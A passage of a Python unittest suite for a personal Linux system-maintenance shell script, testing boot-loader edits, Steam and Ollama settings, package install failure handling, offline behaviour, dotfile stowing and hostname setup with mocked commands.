        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        return r.stdout

    def calls(self):
        p = self.root / "calls"
        return p.read_text() if p.exists() else ""

    def test_limine_splash_removed_once(self):
        self.limine.write_text('TIMEOUT=5\nKERNEL_CMDLINE[default]+="quiet nowatchdog splash rw root=UUID=x"\n')
        self.assertIn("FAILED=0", self.run_it())
        self.assertEqual(self.limine.read_text(),
                         'TIMEOUT=5\nKERNEL_CMDLINE[default]+="quiet nowatchdog rw root=UUID=x"\n')
        self.assertIn("sudo limine-update", self.calls())
        (self.root / "calls").unlink()
        self.assertIn("already set: boot splash off", self.run_it())
        self.assertEqual(self.calls(), "")                     # done: no second rebuild

    def test_conflicting_limine_config_moved_aside_and_output_readable(self):
        # limine-update's real output: colour codes, literal \t, staircased lines
        self.limine.write_text('ESP_PATH="/boot"\nKERNEL_CMDLINE[default]+="quiet splash rw"\n')
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"\n'
                  'if [ "$1" = limine-update ] && ! grep -q "^sudo mv" "$CALLS"; then\n'
                  '  printf "\\033[1;33mWARNING: Detected conflicting config:\\033[0m /boot/EFI/limine/limine.conf\\n'
                  '                WARNING: One or more conflicting Limine config files were detected.\\n'
                  '  \\\\t Limine will load one of these files\\n" >&2; fi\n'
                  'case "$1" in limine-update|mv) exit 0;; esac; "$@"')
        out = self.run_it()
        self.assertIn("sudo mv -- /boot/EFI/limine/limine.conf /boot/EFI/limine/limine.conf.sysup-old", self.calls())
        self.assertEqual(self.calls().count("sudo limine-update"), 2)          # rerun after the move
        self.assertIn("old config moved aside", out)
        self.assertNotIn("\\t", out)
        self.assertNotIn("\x1b[1;33m", out)
        self.assertNotIn("WARNING", out)                                      # clean second run
        self.assertIn("FAILED=0", out)

    def test_grub_splash_last_word(self):
        self.grub.write_text('GRUB_CMDLINE_LINUX_DEFAULT="quiet splash"\nGRUB_TIMEOUT=5\n')
        self.run_it()
        self.assertEqual(self.grub.read_text(), 'GRUB_CMDLINE_LINUX_DEFAULT="quiet"\nGRUB_TIMEOUT=5\n')
        self.assertIn("sudo grub-mkconfig -o /boot/grub/grub.cfg", self.calls())


class LimineLtsDefaultTests(FixtureCase):
    """Feature lts-kernel: linux-cachyos-lts moves to the front of limine's BOOT_ORDER."""

    def setUp(self):
        super().setUp()
        self.conf = self.root / "limine"
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"; [ "$1" = limine-update ] && exit 0; "$@"')
        self.mock("pacman", 'echo "${@: -1}"')

    def run_it(self, features="lts-kernel"):
        self.env["SYSUP_LIMINE_DEFAULT"] = str(self.conf)  # read when sysup is sourced
        r = self.shell(f'SYSUP_FEATURES="{features}"; _limine_lts_default\n'
                       'printf "%s\\n" "${_RESULT_STATES[@]}"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        return r.stdout

    def calls(self):
        p = self.root / "calls"
        return p.read_text() if p.exists() else ""

    def test_lts_moved_first_then_idempotent(self):
        self.conf.write_text('ESP_PATH="/boot"\nBOOT_ORDER="*, *lts, *fallback, Snapshots"\n')
        self.run_it()
        self.assertEqual(self.conf.read_text(), 'ESP_PATH="/boot"\nBOOT_ORDER="*lts, *, *fallback, Snapshots"\n')
        self.assertIn("sudo limine-update", self.calls())
        (self.root / "calls").unlink()
        self.assertIn("already set: starts the LTS kernel", self.run_it())
        self.assertEqual(self.calls(), "")

    def test_missing_boot_order_appended(self):
        self.conf.write_text('ESP_PATH="/boot"\n')
        self.run_it()
        self.assertIn('BOOT_ORDER="*lts, *, *fallback, Snapshots"\n', self.conf.read_text())

    def test_untouched_without_feature_or_lts_package(self):
        orig = 'BOOT_ORDER="*, *lts"\n'
        self.conf.write_text(orig)
        self.run_it(features="")
        self.mock("pacman", "exit 1")
        self.assertIn("not installed", self.run_it())
        self.assertEqual(self.conf.read_text(), orig)
        self.assertNotIn("limine-update", self.calls())

    def test_failed_update_recorded(self):
        self.conf.write_text('BOOT_ORDER="*, *lts"\n')
        self.mock("sudo", '[ "$1" = limine-update ] && exit 1; "$@"')
        self.assertIn("fail", self.run_it())


class GameLauncherRemovalTests(FixtureCase):
    """steam-launchers removes Steam game launchers, nothing else."""

    def test_removes_steam_games_keeps_apps_and_links(self):
        apps = self.home / ".local/share/applications"
        apps.mkdir(parents=True)
        files = {"steam_app_570.desktop": "Exec=steam -applaunch 570",
                 "Celeste.desktop": "Exec=steam steam://rungameid/504230",
                 "discord-1.desktop": "Exec=steam://rungameid/286160 %u",
                 "app.desktop": "Exec=app"}
        for n, ex in files.items():
            (apps / n).write_text(f"[Desktop Entry]\n{ex}\n")
        (self.home / "tracked.desktop").write_text("[Desktop Entry]\nExec=steam -applaunch 1\n")
        (apps / "tracked.desktop").symlink_to(self.home / "tracked.desktop")
        r = self.shell("_steam_no_bigpicture() { :; }; check_app_launchers() { _STALE_REMOVED=1; }; _niri_launcher_hide() { :; }; maintain_launchers")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(sorted(p.name for p in apps.iterdir()), ["app.desktop", "tracked.desktop"])
        # 2026-12-18, user: games and stale apps on one line
        self.assertIn("launchers removed: 3 game(s), 1 stale app(s)", r.stdout)


class SteamBigPictureTests(FixtureCase):
    """Big Picture stays off: StartupMode 7 + Controller_CheckGuideButton 0, only with Steam stopped."""

    REG = ('"Registry"\n{\n\t"HKLM"\n\t{\n\t\t"Software"\n\t\t{\n\t\t\t"Valve"\n\t\t\t{\n'
           '\t\t\t\t"Steam"\n\t\t\t\t{\n\t\t\t\t\t"SteamPID"\t\t"1"\n\t\t\t\t}\n\t\t\t}\n\t\t}\n\t}\n'
           '\t"HKCU"\n\t{\n\t\t"Software"\n\t\t{\n\t\t\t"Valve"\n\t\t\t{\n'
           '\t\t\t\t"Steam"\n\t\t\t\t{\n\t\t\t\t\t"StartupMode"\t\t"4"\n\t\t\t\t\t"language"\t\t"english"\n'
           '\t\t\t\t\t"GPUAccelWebViewsV3"\t\t"1"\n\t\t\t\t}\n\t\t\t}\n\t\t}\n\t}\n}\n')
    LOCAL = ('"UserLocalConfigStore"\n{\n\t"Compatibility"\n\t{\n\t\t"ShowAllTools"\t\t"0"\n\t}\n}\n')

    def setUp(self):
        super().setUp()
        self.reg = self.home / ".steam/registry.vdf"
        self.reg.parent.mkdir()
        self.reg.write_text(self.REG)
        self.local = self.home / ".local/share/Steam/userdata/1/config/localconfig.vdf"
        self.local.parent.mkdir(parents=True)
        self.local.write_text(self.LOCAL)
        self.mock("pgrep", "exit 1")

    def test_sets_both_keys_at_their_blocks(self):
        r = self.shell("_steam_no_bigpicture")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(self.reg.read_text(), self.REG.replace('"StartupMode"\t\t"4"', '"StartupMode"\t\t"7"')
                         .replace('"GPUAccelWebViewsV3"\t\t"1"', '"GPUAccelWebViewsV3"\t\t"0"'))
        self.assertEqual(self.local.read_text(), self.LOCAL.replace(
            '\t}\n}', '\t}\n\t"Controller_CheckGuideButton"\t\t"0"\n}'))
        # idempotent
        self.shell("_steam_no_bigpicture")
        self.assertEqual(self.local.read_text().count("Controller_CheckGuideButton"), 1)

    def test_missing_key_is_added_in_hkcu_only(self):
        self.reg.write_text(self.REG.replace('\t\t\t\t\t"StartupMode"\t\t"4"\n', '')
                            .replace('\t\t\t\t\t"GPUAccelWebViewsV3"\t\t"1"\n', ''))
        self.shell("_steam_no_bigpicture")
        self.assertEqual(self.reg.read_text(), self.REG.replace(
            '"StartupMode"\t\t"4"\n\t\t\t\t\t"language"\t\t"english"\n\t\t\t\t\t"GPUAccelWebViewsV3"\t\t"1"',
            '"language"\t\t"english"\n\t\t\t\t\t"StartupMode"\t\t"7"\n\t\t\t\t\t"GPUAccelWebViewsV3"\t\t"0"'))

    def test_rewrite_by_rename_keeps_mode_and_skips_unchanged(self):
        self.reg.chmod(0o640)
        self.shell("_steam_no_bigpicture")
        self.assertEqual(self.reg.stat().st_mode & 0o777, 0o640)
        inode = self.reg.stat().st_ino
        self.shell("_steam_no_bigpicture")   # nothing to change: file left alone
        self.assertEqual(self.reg.stat().st_ino, inode)
        self.assertEqual(sorted(p.name for p in self.reg.parent.iterdir() if p.name.startswith("registry.vdf.")), [])

    def test_untouched_while_steam_runs(self):
        self.mock("pgrep", "exit 0")
        self.shell("_steam_no_bigpicture")
        self.assertEqual((self.reg.read_text(), self.local.read_text()), (self.REG, self.LOCAL))


class OllamaUpdateTests(FixtureCase):
    """Updates re-pull the models, then rebuild each Modelfile, only where wanted."""

    def setUp(self):
        super().setUp()
        self.mock("ollama", 'printf "%s\\n" "ollama $*" >> "$CALLS"; exit 0')
        self.mock("systemctl", 'exit 0')
        mf = self.home / "Projects/dots/scripts/.local/share/ollama"
        mf.mkdir(parents=True)
        (mf / "qwen4.Modelfile").write_text("FROM x\n")
        Path(self.env["SYSUP_PLAN_DIR"], "ollama-models.list").write_text("qwen4\n")

    def calls(self):
        f = Path(self.env["CALLS"])
        return [l.split(" -f ")[0] for l in f.read_text().splitlines()
                if l.startswith("ollama ")] if f.exists() else []

    def test_update_pulls_then_rebuilds_modelfile(self):
        r = self.shell('SYSUP_FEATURES="ollama-model"; update_ollama')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(self.calls(), ["ollama pull qwen4", "ollama create qwen4"])

    def test_update_checks_models_once_a_day_or_after_an_edit(self):
        run = 'SYSUP_FEATURES="ollama-model"; mkdir -p "$STAMP_DIR"; update_ollama'
        self.shell(run); self.shell(run)
        self.assertEqual(len(self.calls()), 2)
        mf = self.home / "Projects/dots/scripts/.local/share/ollama/qwen4.Modelfile"
        os.utime(mf, (time.time() + 5,) * 2)
        self.shell(run)
        self.assertEqual(len(self.calls()), 4)
        self.mock("ollama", "exit 1")   # a failed run is tried again
        (self.home / ".state/dots/ollama-models").unlink()
        self.shell(run)
        self.assertFalse((self.home / ".state/dots/ollama-models").exists())

    def test_failed_pull_is_recorded(self):
        self.mock("ollama", 'printf "%s\\n" "ollama $*" >> "$CALLS"; exit 1')
        r = self.shell('SYSUP_FEATURES="ollama-model"; update_ollama; printf "%s\\n" "${WARNINGS[@]}"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("ollama pull qwen4", r.stdout)

    def test_update_skips_without_feature_or_service(self):
        r = self.shell('SYSUP_FEATURES=""; update_ollama')
        self.assertEqual((r.returncode, self.calls()), (0, []), r.stdout + r.stderr)
        self.mock("systemctl", 'exit 3')
        r = self.shell('SYSUP_FEATURES="ollama-model"; update_ollama')
        self.assertEqual((r.returncode, self.calls()), (0, []), r.stdout + r.stderr)



class InstallFailureDetailTests(FixtureCase):
    def run_install(self, error):
        self.plan("paru-install.list", "dux-shell\n")
        self.plan("flatpak-install.list", "")
        self.mock("pacman", "exit 0")
        self.mock("flatpak", "exit 0")
        self.mock("paru", 'echo attempt >> "$CALLS"\nprintf "%s\\n" ' + shlex.quote(error) + '\nexit 1')
        return self.shell('''
_upgrade_system() { :; }
refresh_mirrors() { echo REFRESHED; }
update_ollama() { :; }
install_user_tools() { :; }
clean_caches() { echo CLEANED; }; CLEAN=true
if install_all; then :; fi
print_recap
''')

    def test_conflict_skips_mirror_retry_and_reports_cause(self):
        r = self.run_install("error: failed to prepare transaction (conflicting dependencies)")
        self.assertNotEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertNotIn("REFRESHED", r.stdout)
        self.assertEqual(Path(self.env["CALLS"]).read_text().count("attempt"), 1)
        self.assertIn("CLEANED", r.stdout)
        recap = r.stdout.split("▶ Report")[-1]
        self.assertIn("conflicting dependencies", recap)

    def test_aur_build_failure_skips_mirror_retry(self):
        # A mirror refresh can't fix a PKGBUILD: the retry only rebuilt the same package.
        r = self.run_install("error: packages failed to build: dux-shell-1.0-1")
        self.assertNotIn("REFRESHED", r.stdout)
        self.assertEqual(Path(self.env["CALLS"]).read_text().count("attempt"), 1)
        self.assertIn("AUR build failed", r.stdout.split("▶ Report")[-1])

    def test_paru_aur_conflict_skips_mirror_retry(self):
        # paru's own AUR conflict check, not pacman's wording (2026-11-01 log).
        r = self.run_install("error: can not install conflicting packages with --noconfirm")
        self.assertNotIn("REFRESHED", r.stdout)
        self.assertEqual(Path(self.env["CALLS"]).read_text().count("attempt"), 1)
        self.assertIn("conflicting packages", r.stdout.split("▶ Report")[-1])

    def test_recorded_package_failure_does_not_abort_the_run(self):
        # A failure already recorded in the recap must not trip errexit/the ERR
        # trap and skip later phases ("remaining work aborted").
        self.plan("paru-install.list", "dux-shell\n")
        self.plan("flatpak-install.list", "")
        self.mock("pacman", "exit 0")
        self.mock("flatpak", "exit 0")
        self.mock("paru", 'echo "error: failed to prepare transaction (conflicting dependencies)"; exit 1')
        r = self.shell('''
_upgrade_system() { :; }
update_ollama() { :; }
install_user_tools() { :; }
clean_caches() { :; }
install_all
echo NEXT_PHASE
print_recap
''')
        self.assertIn("NEXT_PHASE", r.stdout, r.stdout + r.stderr)
        self.assertNotEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_download_failure_retries_and_reports_cause(self):
        r = self.run_install("error: failed retrieving file 'example.pkg.tar.zst'")
        self.assertNotEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("REFRESHED", r.stdout)
        self.assertEqual(Path(self.env["CALLS"]).read_text().count("attempt"), 2)
        self.assertIn("failed retrieving file", r.stdout.split("▶ Report")[-1])


    def test_download_failure_after_conflict_check_line_is_not_a_conflict(self):
        # pacman prints "looking for conflicting packages..." on every run; a
        # download failure after it must still get the mirror retry (2026-12-04).
        r = self.run_install("looking for conflicting packages...\n"
                             "error: failed retrieving file 'x.pkg.tar.zst' from m : Could not resolve host: m\n"
                             "error: failed to commit transaction (failed to retrieve some files)")
        self.assertIn("REFRESHED", r.stdout)
        self.assertNotIn("Package conflict", r.stdout)


class OfflineTests(FixtureCase):
    """DNS down (guest Wi-Fi, 2026-12-04): network steps are skipped with one warning."""

    STUBS = '''
SYSUP_NET_WAIT=0 SYSUP_NET_TRIES=3
_upgrade_system() { echo UPGRADED; }
_install_list() { echo INSTALLED; }
update_ollama() { :; }; update_projects() { echo PULLED; }; update_claude_plugins() { :; }
install_user_tools() { echo TOOLS; }; install_codex() { :; }
clean_caches() { echo CLEANED; }; CLEAN=true
'''

    def getent_calls(self):
        f = Path(self.env["CALLS"] + ".getent")
        return f.read_text().count("x") if f.exists() else 0

    def test_offline_skips_network_steps(self):
        self.mock("getent", 'echo x >> "$CALLS.getent"; exit 2')
        self.plan("flatpak-install.list", "org.example.App\n")
        r = self.shell(self.STUBS + 'install_all; print_recap')
        self.assertNotEqual(r.returncode, 0, r.stdout + r.stderr)
        for word in ("UPGRADED", "INSTALLED", "PULLED", "TOOLS"):
            self.assertNotIn(word, r.stdout)
        self.assertIn("CLEANED", r.stdout)
        self.assertNotIn("flatpak", Path(self.env["CALLS"]).read_text() if Path(self.env["CALLS"]).exists() else "")
        self.assertIn("offline (DNS)", r.stdout.split("▶ Report")[-1])
        self.assertEqual(self.getent_calls(), 3)

    def test_dns_back_after_retry_runs_everything(self):
        self.mock("getent", 'echo x >> "$CALLS.getent"; [[ $(grep -c x "$CALLS.getent") -ge 2 ]]')
        r = self.shell(self.STUBS + 'install_all')
        self.assertIn("UPGRADED", r.stdout)
        self.assertIn("PULLED", r.stdout)
        self.assertNotIn("offline", r.stdout)
        self.assertEqual(self.getent_calls(), 2)

    def test_update_offline_skips_malware_pull_and_mirrors(self):
        self.mock("getent", 'echo x >> "$CALLS.getent"; exit 2')
        r = self.shell(self.STUBS + '''
detect_machine() { :; }; check_aur_malware() { echo MALWARE; }; refresh_mirrors() { echo MIRRORS; }
check_held_updates() { :; }; _refresh_update_count() { :; }; enable_services() { :; }; optimize_system() { :; }; check_flatpak_orphans() { :; }
deploy_dotfiles() { :; }; dms_import() { :; }
update''')
        self.assertNotIn("MALWARE", r.stdout)
        self.assertNotIn("MIRRORS", r.stdout)
        self.assertEqual(self.getent_calls(), 3)  # one probe series per run


    def test_sources_offline_skips_keyring_wipe_and_clones(self):
        self.mock("getent", 'echo x >> "$CALLS.getent"; exit 2')
        r = self.shell(self.STUBS + '''
install_paru() { echo PARU; }; reset_keyrings() { echo KEYRINGS; }
setup_linux_surface_repo() { echo SURFACE; }; refresh_mirrors() { echo MIRRORS; }
clone_projects() { echo CLONES; }
phase_sources; echo RC=$?''')
        for word in ("PARU", "KEYRINGS", "SURFACE", "MIRRORS", "CLONES"):
            self.assertNotIn(word, r.stdout)
        self.assertIn("RC=0", r.stdout)
        self.assertIn("offline (DNS)", r.stdout)

    def test_bootstrap_offline_does_not_die_on_malware_gate(self):
        self.mock("getent", 'echo x >> "$CALLS.getent"; exit 2')
        r = self.shell(self.STUBS + '''
_ensure_dots_repo() { :; }; print_recap() { :; }
_check_packages_against_malware() { echo GATE; }; check_aur_malware() { echo GATE; }
_run_phase() { echo "RUN:$1"; }
SYSUP_ACTIONS="sources,install"; bootstrap; echo DONE''')
        self.assertNotIn("GATE", r.stdout)
        self.assertIn("DONE", r.stdout, r.stdout + r.stderr)


class ProvidedNameTests(FixtureCase):
    """A listed name answered by a provider (vectorcraft → vectorcraft-bin) is not installed."""

    def setUp(self):
        super().setUp()
        # pacman -Qq resolves provides: asking for X prints the provider's name.
        self.mock("pacman", '''
printf "%s\\n" "pacman $*" >> "$CALLS"
case "$*" in
  "-Qq vectorcraft"|"-Qqe vectorcraft") echo vectorcraft-bin ;;
  "-Qq sddm"|"-Qqe sddm") echo sddm ;;
  *) exit 1 ;;
esac''')
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"; exit 0')

    def calls(self):
        return Path(self.env["CALLS"]).read_text()

    def test_demote_skips_provider(self):
        self.plan("paru-demote.list", "vectorcraft\n")
        r = self.shell('_demote_packages')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertNotIn("Demoting", r.stdout)


class NvidiaNiriTests(FixtureCase):
    """One-time niri VRAM fix: written via sudo only on profiles with the nvidia feature."""

    def setUp(self):
        super().setUp()
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"; [[ "$1" == install ]] && cp "${@: -2:1}" "$CALLS.tee"; exit 0')

    def test_writes_profile_with_feature(self):
        r = self.shell('SYSUP_FEATURES="nvidia"; _act nvidia-niri setup_nvidia_niri; printf "%s\\n" "${_RESULT_STATES[@]}"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = Path(self.env["CALLS"]).read_text()
        self.assertIn("sudo install -D -m 0644 -- ", calls)
        written = Path(self.env["CALLS"] + ".tee").read_text()
        self.assertIn('"GLVidHeapReuseRatio", "value": 0', written)
        self.assertIn('"matches": "niri"', written)
        self.assertTrue(r.stdout.strip().endswith("ok"), r.stdout)

    def test_skips_without_feature(self):
        r = self.shell('SYSUP_FEATURES="amd-gpu-tuning"; _act nvidia-niri setup_nvidia_niri; printf "%s\\n" "${_RESULT_STATES[@]}"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertFalse(Path(self.env["CALLS"]).exists())
        self.assertTrue(r.stdout.strip().endswith("skip"), r.stdout)


class VmSetupFeatureTests(FixtureCase):
    """setup_vms must not touch /mnt/data on profiles without windows-vm."""

    def test_skips_without_feature(self):
        self.mock("docker", 'printf "%s\\n" "docker $*" >> "$CALLS"; exit 0')
        self.mock("mkdir", 'printf "%s\\n" "mkdir $*" >> "$CALLS"; exit 0')
        r = self.shell('SYSUP_FEATURES="linux-surface"; _act vms setup_vms; printf "%s\\n" "${_RESULT_STATES[@]}"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = Path(self.env["CALLS"]).read_text() if Path(self.env["CALLS"]).exists() else ""
        self.assertNotIn("/mnt/data", calls)
        self.assertNotIn("docker", calls)
        self.assertTrue(r.stdout.strip().endswith("skip"), r.stdout)


class MalwareReportTests(FixtureCase):
    def test_check_reports_failed_definitions_and_continues(self):
        r = self.shell('_update_malware_defs() { return 1; }\n'
                       'check_aur_malware_report\necho AFTER\nprint_recap')
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("AFTER", r.stdout)
        self.assertIn("failed to update definitions", r.stdout + r.stderr)

    def test_gate_still_stops(self):
        r = self.shell('_update_malware_defs() { return 1; }\ncheck_aur_malware\necho AFTER')
        self.assertNotEqual(r.returncode, 0)
        self.assertNotIn("AFTER", r.stdout)


class StowRepoWinsTests(FixtureCase):
    def test_live_file_in_the_way_is_moved_aside(self):
        live = self.home / ".config/app/conf.txt"
        live.parent.mkdir(parents=True)
        live.write_text("live")
        self.mock("stow", 'echo "  * cannot stow pkg/.config/app/conf.txt over existing target .config/app/conf.txt since neither a link nor a directory and --adopt not specified" >&2; exit 1')
        r = self.shell('STAMP_DIR="$HOME/.state/dots"; _stow_repo_wins app --restow -t "$HOME" app; echo rc=$?')
        self.assertIn("rc=0", r.stdout, r.stdout + r.stderr)
        self.assertFalse(live.exists())
        backups = list((self.home / ".state/dots").glob("stow-replaced-*/app/.config/app/conf.txt"))
        self.assertEqual([b.read_text() for b in backups], ["live"])

    @unittest.skipUnless(shutil.which("stow"), "needs GNU stow")
    def test_real_dir_is_refolded_and_extra_files_kept(self):
        (self.bin / "stow").unlink()
        for n in ("stow", "perl", "find", "realpath", "dirname", "cmp", "env"):
            if shutil.which(n) and not (self.bin / n).exists():
                (self.bin / n).symlink_to(shutil.which(n))
        sets = self.root / "set"
        (sets / "app/.config/app").mkdir(parents=True)
        (sets / "app/.config/app/conf").write_text("repo")
        live = self.home / ".config/app"
        live.mkdir(parents=True)
        (live / "conf").write_text("live")
        (live / "extra").write_text("mine")
        r = self.shell(f'STAMP_DIR="$HOME/.state/dots"; cd "{sets}"\n'
                       '_stow_repo_wins app --restow -t "$HOME" app && stow --restow -t "$HOME" app\n'
                       '_warn_unfolded app')
        self.assertTrue(live.is_symlink(), r.stdout + r.stderr)
        self.assertEqual((live / "conf").read_text(), "repo")
        self.assertEqual((sets / "app/.config/app/extra").read_text(), "mine")
        self.assertIn("refolded", r.stdout)

    def test_nothing_in_the_way_returns_1(self):
        self.mock("stow", 'echo "  * existing target is not owned by stow: .config/x" >&2; exit 1')
        r = self.shell('STAMP_DIR="$HOME/.state/dots"; _stow_repo_wins app -t "$HOME" app || echo rc=1')
        self.assertIn("rc=1", r.stdout)


class PruneUnlistedTests(FixtureCase):
    def test_nothing_premarked_marked_uninstalled_unmarked_left_alone(self):
        # fzf mock: fails if anything is pre-marked, then the user marks the apps group.
        self.mock("fzf", 'case "$*" in *load:pos*) exit 9;; esac; '
                  'awk -F"\\t" \'$1 ~ /^@/ { g++; next } g == 1 { print }\'')
        self.mock("flatpak", 'printf "%s\\n" "flatpak $*" >> "$CALLS"')
        r = self.shell(
            # No second question (2026-12-21, user): a _confirm would answer no here.
            "_fix_tty() { return 0; }\n_confirm() { return 1; }\n"
            "_py() { case $1 in unlisted) printf 'paru\\tgimp\\nparu\\tnvidia-open-dkms\\nflatpak\\torg.foo.App\\nparu\\tlinux\\n' ;;"
            " add) echo \"ADD $*\" >> \"$CALLS\" ;; esac; }\n"
            "_demote_packages() { echo \"DEMOTE $(tr '\\n' ' ' < \"$SYSUP_PLAN_DIR/paru-demote.list\")\" >> \"$CALLS\"; }\n"
            "prune_unlisted")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = (self.root / "calls").read_text()
        self.assertIn("DEMOTE gimp ", calls)
        self.assertIn("flatpak uninstall -y --noninteractive -- org.foo.App", calls)
        self.assertNotIn("ADD", calls)                                 # unmarked: not ignored
        self.assertNotIn("nvidia-open-dkms", calls)
        self.assertNotIn("linux", calls)                               # protected: never offered


    def run_update_with_unlisted(self, unlisted, tty=True, interactive="true", prune="true"):
        self.mock("fzf", "exit 0")
        return self.shell(
            f"PRUNE={prune}; INTERACTIVE={interactive}\n_fix_tty() {{ {'return 0' if tty else 'return 1'}; }}\n"
            "detect_machine() { :; }\n_wait_online() { return 1; }\ninstall_all() { echo INSTALL >> \"$CALLS\"; }\n"
            "check_held_updates() { :; }; _refresh_update_count() { :; }; enable_services() { :; }; optimize_system() { :; }; _dms_niri_only() { :; }; _keyboard_layout() { :; }\ncheck_flatpak_orphans() { :; }\n"
            f"_py() {{ [[ $1 == unlisted ]] && printf '{unlisted}'; return 0; }}\n"
            "prune_unlisted() { echo PRUNE >> \"$CALLS\"; }\n"
            "deploy_dotfiles() { :; }; dms_import() { :; }\nupdate")

    def test_update_offers_picker_when_unlisted_apps_exist(self):
        r = self.run_update_with_unlisted("paru\\tgimp\\n")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        # Before the upgrade (2026-12-18, user): nothing is downloaded for apps about to go.
        self.assertEqual((self.root / "calls").read_text(), "PRUNE\nINSTALL\n")

    def test_update_without_prune_option_offers_nothing(self):
        # 2026-12-19, user: removing unlisted apps is a checkable option of the update (--prune).
        r = self.run_update_with_unlisted("paru\\tgimp\\n", prune="false")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual((self.root / "calls").read_text(), "INSTALL\n")

    def test_update_reports_picker_failure(self):
        r = self.shell("""
PRUNE=true
detect_machine() { :; }
_wait_online() { return 1; }
install_all() { :; }
check_held_updates() { :; }; _refresh_update_count() { :; }; enable_services() { :; }; optimize_system() { :; }; _dms_niri_only() { :; }; _keyboard_layout() { :; }
check_flatpak_orphans() { :; }
_prune_before_update() { _failw prune-unlisted "could not uninstall app"; }
deploy_dotfiles() { :; }; dms_import() { :; }
update
""")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("could not uninstall app", r.stdout.split("▶ Report")[-1])

    def test_offline_audit_runs_local_checks(self):
        r = self.shell("""
_wait_online() { return 1; }
AUDIT_CHECKS=(local_check)
local_check() { echo LOCAL; }
check
""")
        self.assertIn("LOCAL", r.stdout)

    def test_update_checks_requested_and_installed_packages_before_install(self):
        r = self.shell("""
detect_machine() { :; }
_wait_online() { return 0; }
_check_packages_against_malware() { echo REQUESTED; }
check_aur_malware() { echo INSTALLED; }
refresh_mirrors() { :; }
install_all() { echo INSTALL; }
check_held_updates() { :; }; _refresh_update_count() { :; }; enable_services() { :; }; optimize_system() { :; }; _dms_niri_only() { :; }; _keyboard_layout() { :; }
check_flatpak_orphans() { :; }
deploy_dotfiles() { :; }; dms_import() { :; }
update
""")
        self.assertEqual([line for line in r.stdout.splitlines()
                          if line in ("REQUESTED", "INSTALLED", "INSTALL")],
                         ["REQUESTED", "INSTALLED", "INSTALL"])

    def test_offline_audit_skips_network_checks(self):
        self.mock("fwupdmgr", 'echo x >> "$CALLS"')
        r = self.shell("""
_NET_STATE=offline
AUDIT_CHECKS=(check_held_updates check_firmware)
_held_packages() { echo held; }
_run_audit_checks
print_recap
""")
        self.assertIn("held-updates", r.stdout)
        self.assertIn("offline", r.stdout)
        self.assertFalse(Path(self.env["CALLS"]).exists())

    def test_update_never_prunes_without_terminal_or_with_nothing_unlisted(self):
        for kw in ({"tty": False}, {"interactive": "false"}):
            self.run_update_with_unlisted("paru\\tgimp\\n", **kw)
        self.run_update_with_unlisted("")
        self.assertNotIn("PRUNE", (self.root / "calls").read_text())


class HostnameTests(FixtureCase):
    def test_sets_profile_hostname_once(self):
        self.mock("hostnamectl", 'echo desktop')
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"')
        etc = self.root / "etc"
        etc.mkdir()
        (etc / "hosts").write_text("127.0.0.1  localhost\n127.0.1.1  vj-desktop\n")
        self.env["SYSUP_ETC"] = str(etc)
        r = self.shell('SYSUP_SET_HOSTNAME=vj-desktop; _set_hostname')
        self.assertIn("sudo hostnamectl hostname vj-desktop", (self.root / "calls").read_text(), r.stdout + r.stderr)
        self.mock("hostnamectl", 'echo vj-desktop')
        (self.root / "calls").unlink()
        self.shell('SYSUP_SET_HOSTNAME=vj-desktop; _set_hostname')
        self.assertFalse((self.root / "calls").exists())

    def test_hosts_line_follows_hostname(self):
        # The installer's name stayed in /etc/hosts after the rename (viridjan_desktop, 2026-12-20).
        self.mock("hostnamectl", 'echo vj-desktop')
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"; "$@"')
        etc = self.root / "etc"
        etc.mkdir()
        hosts = etc / "hosts"
        hosts.write_text("127.0.0.1  localhost\n127.0.1.1  viridjan_desktop\n")
        self.env["SYSUP_ETC"] = str(etc)
        r = self.shell('SYSUP_SET_HOSTNAME=vj-desktop; _set_hostname')
        self.assertEqual(hosts.read_text(), "127.0.0.1  localhost\n127.0.1.1  vj-desktop\n", r.stdout + r.stderr)
        (self.root / "calls").unlink()
        self.shell('SYSUP_SET_HOSTNAME=vj-desktop; _set_hostname')
        self.assertFalse((self.root / "calls").exists())


class LocalChangesTests(FixtureCase):
    @unittest.skipUnless(shutil.which("git"), "needs git")
    def test_diff_against_upstream_goes_into_report(self):
        (self.bin / "git").unlink()
        for n in ("git", "stat", "wc", "env", "uname"):
            if shutil.which(n) and not (self.bin / n).exists():
                (self.bin / n).symlink_to(shutil.which(n))
        dots = self.home / "Projects/dots"
        env = {**self.env, "PATH": os.environ["PATH"], "GIT_CONFIG_GLOBAL": "/dev/null",
               "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@t"}
        g = lambda *a: subprocess.run(["git", "-C", str(dots), *a], check=True, capture_output=True, env=env)
        (dots / "fish").mkdir(parents=True)
        (dots / "fish/config.fish").write_text("set a 1\n")
        g("init", "-q"); g("add", "."); g("commit", "-qm", "base")
        (dots / "fish/config.fish").write_text("set a 2\n")
        (dots / "fish/new.fish").write_text("echo new\n")
